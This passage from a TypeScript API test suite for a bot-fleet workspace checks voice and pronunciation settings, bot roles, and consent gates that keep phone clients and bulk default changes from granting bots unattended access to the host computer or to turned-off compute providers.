      const tooLong = await api("PATCH", `/api/bots/${bot.id}`, { section: "x".repeat(61) });
      expect(tooLong.status).toBe(400);
      const cleared = await api("PATCH", `/api/bots/${bot.id}`, { section: null });
      expect(cleared.body.bot.section).toBeUndefined();
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("hands the Chief of Staff role over inside a section, and will not archive the chief", async () => {
    const first = (await api("POST", "/api/bots", { name: "Chief One" })).body.bot;
    const second = (await api("POST", "/api/bots", { name: "Chief Two" })).body.bot;
    try {
      await api("PATCH", `/api/bots/${first.id}`, { section: SECTION });
      await api("PATCH", `/api/bots/${second.id}`, { section: SECTION });
      const fleet = async () => (await api("GET", "/api/bots")).body.bots as Array<{ id: string; chiefOfStaff?: boolean }>;

      expect((await api("PATCH", `/api/bots/${first.id}`, { chiefOfStaff: true })).body.bot).toMatchObject({
        chiefOfStaff: true,
      });
      // electing the second demotes the first, in the stored roster
      expect((await api("PATCH", `/api/bots/${second.id}`, { chiefOfStaff: true })).status).toBe(200);
      const after = await fleet();
      expect(after.find((entry) => entry.id === second.id)?.chiefOfStaff).toBe(true);
      expect(after.find((entry) => entry.id === first.id)?.chiefOfStaff).toBeFalsy();

      // the harness refuses to archive the chief; the demote-then-archive
      // pair the desktop sends is how a chief is archived
      const refused = await api("PATCH", `/api/bots/${second.id}`, { hidden: true });
      expect(refused.status).toBe(400);
      expect(refused.body.error).toMatch(/choose another Chief of Staff/i);
      const demoted = await api("PATCH", `/api/bots/${second.id}`, { hidden: true, chiefOfStaff: false });
      expect(demoted.status).toBe(200);
      expect(demoted.body.bot).toMatchObject({ hidden: true });
    } finally {
      await api("DELETE", `/api/bots/${first.id}`);
      await api("DELETE", `/api/bots/${second.id}`);
    }
  });
});

describe("workspace voice settings", () => {
  it("hands every client the default voice by id and the pronunciation list in force", async () => {
    const saved = await api("PUT", "/api/config", { tts: { voice: "jay-wedgeworth-001" } });
    expect(saved.status).toBe(200);
    expect(saved.body.tts.voice).toBe("jay-wedgeworth-001");
    const status = await api("GET", "/api/config");
    expect(status.body.tts.voice).toBe("jay-wedgeworth-001");
    // Never saved yet: the seeded list, so a client never has to know it.
    expect(status.body.tts.pronunciations).toEqual(expect.arrayContaining([
      { term: "SQL", say: "sequel" },
      { term: "OAuth", say: "oh auth" },
    ]));
  });

  it("saves the list through PUT /api/config with the shared validation", async () => {
    const ok = await api("PUT", "/api/config", { tts: { pronunciations: [{ term: "SQL", say: "S Q L" }] } });
    expect(ok.status).toBe(200);
    expect(ok.body.tts.pronunciations).toEqual([{ term: "SQL", say: "S Q L" }]);
    const dup = await api("PUT", "/api/config", { tts: { pronunciations: [{ term: "a", say: "x" }, { term: "A", say: "y" }] } });
    expect(dup.status).toBe(400);
  });

  it("lets the phone's narrow route change the default voice, and nothing else", async () => {
    const res = await api("PATCH", "/api/tts/default-voice", { voice: "English_Graceful_Lady", profile: { name: "Side Door" } });
    expect(res.status).toBe(200);
    expect(res.body.tts.voice).toBe("English_Graceful_Lady");
    expect((await api("GET", "/api/config")).body.profile?.name).not.toBe("Side Door");
    // A Personal Voice belongs to one device; blank and junk are refused.
    const personal = await api("PATCH", "/api/tts/default-voice", { voice: "personal:Jay" });
    expect(personal.status).toBe(400);
    expect(personal.body.error).toContain("Personal Voices stay on the device");
    expect((await api("PATCH", "/api/tts/default-voice", { voice: "  " })).status).toBe(400);
    expect((await api("PATCH", "/api/tts/default-voice", { voice: "a\u0000b" })).status).toBe(400);
    expect((await api("PATCH", "/api/tts/default-voice", { voice: 7 })).status).toBe(400);
    expect((await api("GET", "/api/config")).body.tts.voice).toBe("English_Graceful_Lady");
    // The MiniMax id is kept exactly; MiniMax ids are case-sensitive.
    const exact = await api("PATCH", "/api/tts/default-voice", { voice: "jay-wedgeworth-001" });
    expect(exact.body.tts.voice).toBe("jay-wedgeworth-001");
  });

  it("keeps a cloned voice out of the workspace default until the switch asks for it", async () => {
    const cloned = await api("POST", "/api/tts/custom-voice", { voiceId: "jay-clone-001", label: "Jay Clone" });
    expect(cloned.status).toBe(200);
    // Off by default: a clone is not the workspace default, on either door.
    const phone = await api("PATCH", "/api/tts/default-voice", { voice: "jay-clone-001" });
    expect(phone.status).toBe(400);
    expect(phone.body.error).toContain("Use My Cloned Voice");
    const mac = await api("PUT", "/api/config", { tts: { voice: "jay-clone-001" } });
    expect(mac.status).toBe(400);
    expect(mac.body.error).toContain("Use My Cloned Voice");
    // A bot's own voice is not the workspace default, so the switch never
    // touches it: the clone still works for the bot that was given it.
    const bot = (await api("POST", "/api/bots", { name: "Clone Voice Bot" })).body.bot;
    const own = await api("PATCH", `/api/bots/${bot.id}/profile`, { voice: "jay-clone-001" });
    expect(own.status).toBe(200);
    expect(own.body.bot.voice).toBe("jay-clone-001");
    // One save that turns the switch on and names the clone is allowed:  the
    // switch and the voice are read as one request, not two.
    const both = await api("PUT", "/api/config", { tts: { useClonedVoice: true, voice: "jay-clone-001" } });
    expect(both.status).toBe(200);
    expect(both.body.tts.voice).toBe("jay-clone-001");
    // And one save that turns the switch off and names the clone is not.
    const offWithClone = await api("PUT", "/api/config", { tts: { useClonedVoice: false, voice: "jay-clone-001" } });
    expect(offWithClone.status).toBe(400);
    expect(offWithClone.body.error).toContain("Use My Cloned Voice");
    // Turning the switch off keeps a voice named in the same request:  it is
    // the user's own choice, and it is not a clone.
    const offWithVoice = await api("PUT", "/api/config", { tts: { useClonedVoice: false, voice: "English_Graceful_Lady" } });
    expect(offWithVoice.status).toBe(200);
    expect(offWithVoice.body.tts.voice).toBe("English_Graceful_Lady");
    // The switch turns it on, and then the clone can be the default.
    const on = await api("PUT", "/api/config", { tts: { useClonedVoice: true } });
    expect(on.status).toBe(200);
    expect(on.body.tts.useClonedVoice).toBe(true);
    const picked = await api("PATCH", "/api/tts/default-voice", { voice: "jay-clone-001" });
    expect(picked.status).toBe(200);
    expect(picked.body.tts.voice).toBe("jay-clone-001");
    // Turning the switch off clears a cloned default, so off means off.
    const off = await api("PUT", "/api/config", { tts: { useClonedVoice: false } });
    expect(off.status).toBe(200);
    expect(off.body.tts.useClonedVoice).toBe(false);
    expect(off.body.tts.voice).toBe("");
    expect((await api("GET", "/api/config")).body.tts.voice).toBe("");
  });

  it("lets the phone's narrow route replace the pronunciation list, with a plain-language refusal", async () => {
    const list = [{ term: "JSON", say: "Jason" }, { term: "kubectl", say: "cube control" }];
    const res = await api("PATCH", "/api/tts/pronunciations", { pronunciations: list, tts: { voice: "Side_Door" } });
    expect(res.status).toBe(200);
    expect(res.body.tts.pronunciations).toEqual(list);
    expect(res.body.tts.voice).not.toBe("Side_Door");
    const bad = await api("PATCH", "/api/tts/pronunciations", { pronunciations: [{ term: "JSON", say: "my JSON" }] });
    expect(bad.status).toBe(400);
    expect(bad.body.error).toContain("which is also on the list");
    expect((await api("PATCH", "/api/tts/pronunciations", {})).status).toBe(400);
    expect((await api("GET", "/api/config")).body.tts.pronunciations).toEqual(list);
  });
});

describe("paired profile Bypass Including This Mac", () => {
  const refusal =
    "Bypass Including This Mac can only be turned on in BotFleet on your computer for a bot that can use This Mac";

  it("refuses a phone that sets only bypassLocalComputer on a bot that can use This Mac", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Phone Bypass Local" })).body.bot;
    const stored = async () =>
      (await api("GET", "/api/bots")).body.bots.find((entry: { id: string }) => entry.id === bot.id);
    try {
      // Explicit This Mac, with Auto off, so the refusal does not depend on
      // the host being Darwin.  Adding the destination alone is not the pair
      // the acknowledgement gates.
      expect((await api("PATCH", `/api/bots/${bot.id}`, { computers: ["vm", "local"] })).status).toBe(200);

      // The hole: a patch that names only this field used to skip
      // pairedProfileRefusal and persist the switch.
      const onlySwitch = await api("PATCH", `/api/bots/${bot.id}/profile`, { bypassLocalComputer: true });
      expect(onlySwitch.status).toBe(403);
      expect(onlySwitch.body.error).toBe(refusal);
      expect((await stored()).bypassLocalComputer).not.toBe(true);

      // A field riding along is not written either.
      const withTitle = await api("PATCH", `/api/bots/${bot.id}/profile`, {
        title: "must not apply",
        bypassLocalComputer: true,
      });
      expect(withTitle.status).toBe(403);
      expect(withTitle.body.error).toBe(refusal);
      const afterRefusal = await stored();
      expect(afterRefusal.title).not.toBe("must not apply");
      expect(afterRefusal.bypassLocalComputer).not.toBe(true);

      // Plain Bypass stays the phone's.  It never answers a This Mac request,
      // and it must not become a stand-in that lets Auto Mode through.
      const plain = await api("PATCH", `/api/bots/${bot.id}/profile`, { bypassPermissions: true });
      expect(plain.status).toBe(200);
      expect((await stored()).bypassPermissions).toBe(true);
      const auto = await api("PATCH", `/api/bots/${bot.id}/profile`, { autoApprove: true });
      expect(auto.status).toBe(403);
      expect((await stored()).autoApprove).not.toBe(true);

      // Turning the switch off is the phone's, including when it was never on.
      expect((await api("PATCH", `/api/bots/${bot.id}/profile`, { bypassLocalComputer: false })).status).toBe(200);

      // The desktop still demands the warning before the switch covers This Mac.
      const quiet = await api("PATCH", `/api/bots/${bot.id}`, { bypassLocalComputer: true });
      expect(quiet.status).toBe(400);
      expect(quiet.body.error).toMatch(/acknowledgeLocalAuto/);
      expect((await stored()).bypassLocalComputer).not.toBe(true);
      const acked = await api("PATCH", `/api/bots/${bot.id}`, {
        bypassLocalComputer: true,
        acknowledgeLocalAuto: true,
      });
      expect(acked.status).toBe(200);
      expect((await stored()).bypassLocalComputer).toBe(true);

      // Off again, from the phone, then a bot that cannot use This Mac may
      // take the switch.  Widening that bot onto This Mac afterwards is a new
      // grant and still stops for the warning.
      expect((await api("PATCH", `/api/bots/${bot.id}/profile`, { bypassLocalComputer: false })).status).toBe(200);
      expect((await api("PATCH", `/api/bots/${bot.id}`, { computers: ["vm"] })).status).toBe(200);
      const allowed = await api("PATCH", `/api/bots/${bot.id}/profile`, { bypassLocalComputer: true });
      expect(allowed.status).toBe(200);
      expect((await stored()).bypassLocalComputer).toBe(true);
      const widen = await api("PATCH", `/api/bots/${bot.id}`, { computers: ["vm", "local"] });
      expect(widen.status).toBe(400);
      expect((await stored()).computers).toEqual(["vm"]);
      const widened = await api("PATCH", `/api/bots/${bot.id}`, {
        computers: ["vm", "local"],
        acknowledgeLocalAuto: true,
      });
      expect(widened.status).toBe(200);
      expect((await stored()).computers).toEqual(["vm", "local"]);
      expect((await stored()).bypassLocalComputer).toBe(true);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });
});

describe("local Auto consent for inherited and discovered computers", () => {
  it("guards config defaults and per-bot Auto while preserving explicit Off", async () => {
    expect((await api("PUT", "/api/config", {
      botDefaults: { computers: ["cloud"], allowedComputers: null },
    })).status).toBe(200);
    const bot = (await api("POST", "/api/bots", { name: "Inherited Auto" })).body.bot;
    try {
      // A cloud-only inherited default has no host path, so Auto itself is
      // harmless and gives the config route a clean before-state.
      expect((await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: true })).status).toBe(200);

      // An empty default restores automatic discovery.  Only Darwin Auto
      // actually mounts the host from that path, so Linux/Windows must not
      // demand host-access consent for a grant the bot can never receive.
      const discovered = await api("PUT", "/api/config", {
        botDefaults: { computers: [], allowedComputers: null },
        profile: { name: "Must Not Persist Before Consent" },
      });
      if (process.platform === "darwin") {
        expect(discovered.status).toBe(400);
        expect(discovered.body.needsAcknowledgement).toEqual(expect.arrayContaining([
          { id: bot.id, name: "Inherited Auto" },
        ]));
        const refusedConfig = (await api("GET", "/api/config")).body;
        expect(refusedConfig.botDefaults.computers).toEqual(["cloud"]);
        expect(refusedConfig.profile?.name).not.toBe("Must Not Persist Before Consent");
        expect((await api("PUT", "/api/config", {
          botDefaults: { computers: [], allowedComputers: null },
          acknowledgeLocalAuto: true,
          acknowledgedBots: [],
        })).status).toBe(409);
        expect((await api("PUT", "/api/config", {
          botDefaults: { computers: [], allowedComputers: null },
          acknowledgeLocalAuto: true,
          acknowledgedBots: discovered.body.needsAcknowledgement,
        })).status).toBe(200);

        // The per-bot route must see the same automatic host fallback when
        // Auto is enabled after the default has already become empty.
        expect((await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: false })).status).toBe(200);
        expect((await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: true })).status).toBe(400);
        expect((await api("PATCH", `/api/bots/${bot.id}`, {
          autoApprove: true,
          acknowledgeLocalAuto: true,
        })).status).toBe(200);
      } else {
        expect(discovered.status).toBe(200);
        expect(discovered.body.needsAcknowledgement).toBeUndefined();
        expect((await api("GET", "/api/config")).body.botDefaults.computers).toEqual([]);
        expect((await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: false })).status).toBe(200);
        expect((await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: true })).status).toBe(200);
      }

      // With Auto off, inheriting an explicit Local default is allowed; the
      // later Auto toggle is the transition that creates the pair.
      expect((await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: false })).status).toBe(200);
      expect((await api("PUT", "/api/config", {
        botDefaults: { computers: ["local"], allowedComputers: null },
      })).status).toBe(200);
      expect((await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: true })).status).toBe(400);
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        autoApprove: true,
        acknowledgeLocalAuto: true,
      })).status).toBe(200);

      // Explicit Off wins over both the workspace default and automatic
      // discovery, so enabling Auto cannot grant this bot a computer.
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        computers: [],
        autoApprove: false,
      })).status).toBe(200);
      expect((await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: true })).status).toBe(200);
      const stored = (await api("GET", "/api/bots")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      expect(stored.computers).toEqual([]);
      expect(stored.autoApprove).toBe(true);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      expect((await api("PUT", "/api/config", {
        botDefaults: { computers: ["cloud"], allowedComputers: null },
      })).status).toBe(200);
    }
  });
});

describe("local Auto consent follows the This Computer provider toggle", () => {
  it("requires the acknowledgement when a config save only turns This Computer back on", async () => {
    // The legacy allowlist stays unrestricted the whole time; only the
    // per-provider toggle moves.  resolveGrants drops Local while
    // computerProviders.localMac is off and mounts it again the moment the
    // toggle flips, so the flip is a host-access widening and must be gated
    // exactly like widening allowedComputers.
    const providers = { asciiBox: true, selfHostedVps: false, localVm: true, localMac: false };
    expect((await api("PUT", "/api/config", {
      botDefaults: { computers: ["cloud"], allowedComputers: null, computerProviders: providers },
    })).status).toBe(200);
    // Automatic discovery with This Computer off has no host path, so this
    // needs no acknowledgement on any platform.
    expect((await api("PUT", "/api/config", {
      botDefaults: { computers: [], allowedComputers: null, computerProviders: providers },
    })).status).toBe(200);
    const bot = (await api("POST", "/api/bots", { name: "Provider Flip Auto" })).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: true })).status).toBe(200);

      const flip = { botDefaults: { computerProviders: { ...providers, localMac: true } } };
      const flipped = await api("PUT", "/api/config", flip);
      if (process.platform === "darwin") {
        expect(flipped.status).toBe(400);
        expect(flipped.body.needsAcknowledgement).toEqual(expect.arrayContaining([
          { id: bot.id, name: "Provider Flip Auto" },
        ]));
        // Refused whole: This Computer is still off.
        const refused = (await api("GET", "/api/config")).body;
        expect(refused.botDefaults.computerProviders.localMac).toBe(false);
        const acked = await api("PUT", "/api/config", {
          ...flip,
          acknowledgeLocalAuto: true,
          acknowledgedBots: flipped.body.needsAcknowledgement,
        });
        expect(acked.status).toBe(200);
        expect(acked.body.botDefaults.computerProviders.localMac).toBe(true);
      } else {
        // Only Darwin Auto mounts the host from automatic discovery.
        expect(flipped.status).toBe(200);
        expect(flipped.body.needsAcknowledgement).toBeUndefined();
      }
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      expect((await api("PUT", "/api/config", {
        botDefaults: {
          computers: ["cloud"],
          allowedComputers: null,
          computerProviders: { asciiBox: true, selfHostedVps: true, localVm: true, localMac: true },
        },
      })).status).toBe(200);
    }
  });
});

describe("cloud computer lifecycle routes honor the provider toggles", () => {
  it("refuses to provision, join, exec or screenshot on a turned-off provider, and still lets it sleep", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Bea Boxless", cloudBackend: "box" })).body.bot;
    try {
      const off = await api("PUT", "/api/config", {
        botDefaults: { computerProviders: { asciiBox: false, selfHostedVps: true, localVm: true, localMac: true } },
      });
      expect(off.status).toBe(200);
      for (const action of ["provision", "join", "exec", "screenshot"]) {
        const refused = await api("POST", `/api/bots/${bot.id}/computer/${action}`, {});
        expect(refused.status).toBe(409);
        expect(String(refused.body.error)).toContain("ASCII.dev Box is turned off");
      }
      // Winding a computer down is never blocked by the toggle.
      const sleep = await api("POST", `/api/bots/${bot.id}/computer/sleep`, {});
      expect(String(sleep.body.error ?? "")).not.toContain("turned off in Computer settings");

      // A VPS bot is not affected by the Box toggle.
      const vpsBot = (await api("PATCH", `/api/bots/${bot.id}`, { cloudBackend: "vps" })).body.bot;
      expect(vpsBot.cloudBackend).toBe("vps");
      const vpsExec = await api("POST", `/api/bots/${bot.id}/computer/exec`, {});
      expect(String(vpsExec.body.error ?? "")).not.toContain("turned off in Computer settings");
    } finally {
      await api("PUT", "/api/config", {
        botDefaults: { computerProviders: { asciiBox: true, selfHostedVps: true, localVm: true, localMac: true } },
      });
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });
});

describe("Local VM lifecycle routes honor the provider toggle", () => {
  it("refuses to create or start a turned-off Local VM from the shared and per-bot routes", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Vic Vmless" })).body.bot;
    try {
      const off = await api("PUT", "/api/config", {
        botDefaults: { computerProviders: { asciiBox: true, selfHostedVps: true, localVm: false, localMac: true } },
      });
      expect(off.status).toBe(200);
      for (const action of ["run", "start"]) {
        const refused = await api("POST", `/api/local-computer/${action}`, {});
        expect(refused.status).toBe(409);
        expect(String(refused.body.error)).toContain("Local VM is turned off");
      }
      const perBot = await api("POST", `/api/bots/${bot.id}/local-computer/run`, {});
      expect(perBot.status).toBe(409);
      expect(String(perBot.body.error)).toContain("Local VM is turned off");
    } finally {
      await api("PUT", "/api/config", {
        botDefaults: { computerProviders: { asciiBox: true, selfHostedVps: true, localVm: true, localMac: true } },
      });
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("lets a turned-on Local VM past the provider gate", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Vera Vm" })).body.bot;
    try {
      const on = await api("PUT", "/api/config", {
        botDefaults: { computerProviders: { asciiBox: true, selfHostedVps: true, localVm: true, localMac: true } },
      });
      expect(on.status).toBe(200);
      // Shared mode allows the bot endpoint to run or create the shared container;
      // it is not blocked by the provider gate or by a legacy App Settings referral.
      // This harness runs with container runtimes switched off (spawnDetached),
      // so the request must reach the runtime layer and be refused THERE, with
      // exactly that message — nothing is created on the machine running the
      // suite.  An unqualified "no gate text" assertion once let a real
      // `docker run` through and orphaned the owner's real Local VM container.
      const perBot = await api("POST", `/api/bots/${bot.id}/local-computer/run`, {});
      expect(perBot.status).toBe(409);
      expect(perBot.body.error).toBe(CONTAINER_RUNTIME_DISABLED_MESSAGE);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });
});

describe("POST /api/bots/apply-defaults (set all bots to default)", () => {
  it("applies the workspace default to every bot, filtered through the allowlist", async () => {
    const ada = (await api("POST", "/api/bots", { name: "Ada Apply" })).body.bot;
    const lin = (await api("POST", "/api/bots", { name: "Lin Apply" })).body.bot;

    // Narrow the operator allowlist so the apply cannot smuggle a blocked
    // destination into a bot's computers list.
    const allow = await api("PUT", "/api/config", { botDefaults: { allowedComputers: ["cloud", "vm"] } });
    expect(allow.status).toBe(200);
    expect(allow.body.botDefaults.allowedComputers).toEqual(["cloud", "vm"]);

    const apply = await api("POST", "/api/bots/apply-defaults", {
      botDefaults: { computers: ["cloud", "vm", "local"] },
    });
    expect(apply.status).toBe(200);
    expect(apply.body.applied).toBeGreaterThanOrEqual(2);
    // The applied set is the workspace default intersected with the
    // allowlist — the client should see exactly what every bot received.
    expect(apply.body.computers).toEqual(["cloud", "vm"]);

    const bots = (await api("GET", "/api/bots")).body.bots;
    const adaAfter = bots.find((b: { id: string }) => b.id === ada.id);
    const linAfter = bots.find((b: { id: string }) => b.id === lin.id);
    expect(adaAfter.computers).toEqual(["cloud", "vm"]);
    expect(linAfter.computers).toEqual(["cloud", "vm"]);

    await api("DELETE", `/api/bots/${ada.id}`);
    await api("DELETE", `/api/bots/${lin.id}`);
  });

  it("intersects the applied set with each bot's resolved cloud provider", async () => {
    // The apply-to-all client sends the legacy destination list, where
    // "cloud" collapses hosted Box and the self-hosted VPS into one entry.
    // Filtering only through the legacy allowlist would write "cloud" to a
    // bot whose real backend's provider toggle is off — a grant the runtime
    // strips again on the bot's next turn.  The apply must store the same
    // answer the runtime computes.
    expect((await api("PUT", "/api/config", {
      botDefaults: {
        allowedComputers: null,
        cloudBackend: "box",
        computerProviders: { asciiBox: false, selfHostedVps: true, localVm: true, localMac: true },
      },
    })).status).toBe(200);
    const boxBot = (await api("POST", "/api/bots", { name: "Box Off Apply" })).body.bot;
    const vpsBot = (await api("POST", "/api/bots", { name: "Vps On Apply" })).body.bot;
    expect((await api("PATCH", `/api/bots/${vpsBot.id}`, { cloudBackend: "vps" })).status).toBe(200);
    try {
      const apply = await api("POST", "/api/bots/apply-defaults", {
        botDefaults: { computers: ["cloud"] },
      });
      expect(apply.status).toBe(200);
      const bots = (await api("GET", "/api/bots")).body.bots;
      // Box-backed bot with Box off: every destination this apply would
      // grant is provider-disabled, so its own choice is left alone rather
      // than overwritten with a disabled provider or stripped to Off.
      expect(bots.find((b: { id: string }) => b.id === boxBot.id).computers ?? []).toEqual([]);
      // VPS-backed bot takes the grant: its resolved provider is on.
      expect(bots.find((b: { id: string }) => b.id === vpsBot.id).computers).toEqual(["cloud"]);
    } finally {
      await api("DELETE", `/api/bots/${boxBot.id}`);
      await api("DELETE", `/api/bots/${vpsBot.id}`);
      expect((await api("PUT", "/api/config", {
        botDefaults: {
          allowedComputers: null,
          cloudBackend: "box",
          computerProviders: { asciiBox: true, selfHostedVps: true, localVm: true, localMac: true },
        },
      })).status).toBe(200);
      // Leave the workspace default harmless for the suites that follow.
      expect((await api("POST", "/api/bots/apply-defaults", {
        botDefaults: { computers: ["cloud"] },
      })).status).toBe(200);
    }
  });

  it("refuses provider policy, which only PUT /api/config may change", async () => {
    const before = (await api("GET", "/api/config")).body.botDefaults;
    for (const policy of [
      { computerProviders: { asciiBox: true, selfHostedVps: true, localVm: true, localMac: false } },
      { vpsMode: "per-bot" },
      { allowedComputers: ["cloud"] },
    ]) {
      const refused = await api("POST", "/api/bots/apply-defaults", {
        botDefaults: { computers: ["cloud"], ...policy },
      });
      expect(refused.status).toBe(400);
      expect(refused.body.error).toMatch(/PUT \/api\/config/);
    }
    const after = (await api("GET", "/api/config")).body.botDefaults;
    expect(after.computerProviders).toEqual(before.computerProviders);
    expect(after.allowedComputers).toEqual(before.allowedComputers);
    expect(after.vpsMode).toEqual(before.vpsMode);
  });

  it("filters an atomic backend switch with the backend being applied", async () => {
    // Box off, VPS on, workspace backend Box.  Applying ["cloud"] together
    // with cloudBackend "vps" must judge each inheriting bot by the VPS
    // toggle it will actually run on, not the Box toggle being replaced.
    expect((await api("PUT", "/api/config", {
      botDefaults: {
        allowedComputers: null,
        cloudBackend: "box",
        computerProviders: { asciiBox: false, selfHostedVps: true, localVm: true, localMac: true },
      },
    })).status).toBe(200);
    const bot = (await api("POST", "/api/bots", { name: "Backend Switch Apply" })).body.bot;
    try {
      const apply = await api("POST", "/api/bots/apply-defaults", {
        botDefaults: { computers: ["cloud"], cloudBackend: "vps" },
      });
      expect(apply.status).toBe(200);
      const after = (await api("GET", "/api/bots")).body.bots.find((b: { id: string }) => b.id === bot.id);
      expect(after.computers).toEqual(["cloud"]);
      expect((await api("GET", "/api/config")).body.botDefaults.cloudBackend).toBe("vps");
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      expect((await api("PUT", "/api/config", {
        botDefaults: {
          allowedComputers: null,
          cloudBackend: "box",
          computerProviders: { asciiBox: true, selfHostedVps: true, localVm: true, localMac: true },
        },
      })).status).toBe(200);
      expect((await api("POST", "/api/bots/apply-defaults", {
        botDefaults: { computers: ["cloud"] },
      })).status).toBe(200);
    }
  });

  it("rejects a non-array destination list and an unknown destination", async () => {
    const notArray = await api("POST", "/api/bots/apply-defaults", { botDefaults: { computers: "cloud" } });
    expect(notArray.status).toBe(400);
    const unknown = await api("POST", "/api/bots/apply-defaults", { botDefaults: { computers: ["box"] } });
    expect(unknown.status).toBe(400);
  });

  it("leaves a bot's own choice alone when the allowlist empties the apply set", async () => {
    const noAllow = await api("PUT", "/api/config", { botDefaults: { allowedComputers: ["cloud"] } });
    expect(noAllow.status).toBe(200);

    const eira = (await api("POST", "/api/bots", { name: "Eira Keep" })).body.bot;
    // The smoke environment is darwin; the host-mac acknowledgement is
    // only required when granting local for the first time.
    const set = await api("PATCH", `/api/bots/${eira.id}`, {
      computers: ["local"],
      autoApprove: true,
      acknowledgeLocalAuto: true,
    });
    expect(set.status).toBe(200);
    expect(set.body.bot.computers).toEqual(["local"]);

    // A workspace default the allowlist blocks entirely must NOT clear
    // the bot's local choice.  The apply's "computers" is the empty
    // intersection, and the runtime treats the bot's own [] as "Off" —
    // not as a permission to overwrite the bot's last named choice.
    const apply = await api("POST", "/api/bots/apply-defaults", {
      botDefaults: { computers: ["local"] },
    });
    expect(apply.status).toBe(200);
    expect(apply.body.computers).toEqual([]);

    const after = (await api("GET", "/api/bots")).body.bots.find((b: { id: string }) => b.id === eira.id);
    // The bot's own previous choice stays put; the apply neither
    // overwrites it (filtered set is empty) nor strips it.
    expect(after.computers).toEqual(["local"]);

    await api("DELETE", `/api/bots/${eira.id}`);
    // restore the open allowlist for the next describe block.  This used to
    // 400 silently — the schema rejected null — which left the allowlist
    // narrowed to ["cloud"] for every test after it.
    const reopen = await api("PUT", "/api/config", { botDefaults: { allowedComputers: null } });
    expect(reopen.status).toBe(200);
    expect(reopen.body.botDefaults.allowedComputers ?? null).toBeNull();
  });

  it("preserves a bot that has been deliberately turned off (computers: [])", async () => {
    const off = (await api("POST", "/api/bots", { name: "Off Bot" })).body.bot;
    const on = (await api("POST", "/api/bots", { name: "On Bot" })).body.bot;

    // Turn the first bot off explicitly.  Empty `computers` array
    // means "Off", distinct from `undefined` (Auto) which inherits
    // the workspace default.
    const set = await api("PATCH", `/api/bots/${off.id}`, { computers: [] });
    expect(set.status).toBe(200);
    expect(set.body.bot.computers).toEqual([]);

    const apply = await api("POST", "/api/bots/apply-defaults", {
      botDefaults: { computers: ["cloud"] },
    });
    expect(apply.status).toBe(200);

    const after = (await api("GET", "/api/bots")).body.bots;
    const offAfter = after.find((b: { id: string }) => b.id === off.id);
    const onAfter = after.find((b: { id: string }) => b.id === on.id);
    // Off bot stays off (apply skips bots with explicit `[]`).
    expect(offAfter.computers).toEqual([]);
    // On bot is patched to the workspace default.
    expect(onAfter.computers).toEqual(["cloud"]);

    await api("DELETE", `/api/bots/${off.id}`);
    await api("DELETE", `/api/bots/${on.id}`);
  });

  it("persists the operator's default unfiltered, and applies the filtered set", async () => {
    // Two different questions with two different answers.  The stored default
    // is what the operator asked for; the applied set is that intersected
    // with the allowlist.  Folding the intersection back into the stored
    // default means re-enabling a destination later cannot bring it back,
    // because the default it would come from was overwritten on the way in.
    expect((await api("PUT", "/api/config", { botDefaults: { allowedComputers: ["cloud"] } })).status).toBe(200);
    const apply = await api("POST", "/api/bots/apply-defaults", {
      botDefaults: { computers: ["cloud", "vm"] },
    });
    expect(apply.status).toBe(200);
    expect(apply.body.computers).toEqual(["cloud"]);
    expect(apply.body.config.botDefaults.computers).toEqual(["cloud", "vm"]);

    // Widening the allowlist afterwards brings the Local VM back with no
    // second trip through the picker.
    expect((await api("PUT", "/api/config", { botDefaults: { allowedComputers: null } })).status).toBe(200);
    const again = await api("POST", "/api/bots/apply-defaults", {});
    expect(again.status).toBe(200);
    expect(again.body.computers).toEqual(["cloud", "vm"]);
  });

  it("still requires the acknowledgement for an unattended autoApprove bot even when the allowlist blocks the destination right now", async () => {
    // The allowlist narrows what applies IMMEDIATELY; what gets PERSISTED as
    // the workspace default is unfiltered, and `resolveGrants` re-applies
    // whatever allowlist is CURRENT every time it reads that stored default.
    // A default blocked today can go live the moment the operator widens the
    // allowlist again, with no request ever having supplied
    // acknowledgeLocalAuto in between — so the gate has to look at what is
    // about to be persisted, not at the empty set the allowlist narrows it
    // to for this one call.
    expect((await api("PUT", "/api/config", { botDefaults: { allowedComputers: ["cloud"] } })).status).toBe(200);
    const auto = (await api("POST", "/api/bots", { name: "Priya Unattended" })).body.bot;
    expect((await api("PATCH", `/api/bots/${auto.id}`, { autoApprove: true })).status).toBe(200);

    // "local" is blocked by the CURRENT allowlist, so the immediately
    // applied set is empty — that must not read as "nothing to acknowledge."
    const blocked = await api("POST", "/api/bots/apply-defaults", {
      botDefaults: { computers: ["local"] },
    });
    expect(blocked.status).toBe(400);
    expect(blocked.body.needsAcknowledgement.map((entry: { id: string }) => entry.id)).toContain(auto.id);

    // And the blocked default was not persisted either — nothing for a
    // later, wider allowlist to suddenly bring to life.
    const cfgBlocked = (await api("GET", "/api/config")).body;
    expect(cfgBlocked.botDefaults?.computers ?? []).not.toContain("local");

    // With the acknowledgement, the default is allowed to persist — still
    // filtered to nothing right now, because the allowlist still says so.
    const acked = await api("POST", "/api/bots/apply-defaults", {
      botDefaults: { computers: ["local"] },
      acknowledgeLocalAuto: true,
      acknowledgedBots: blocked.body.needsAcknowledgement,
    });
    expect(acked.status).toBe(200);
    expect(acked.body.computers).toEqual([]);
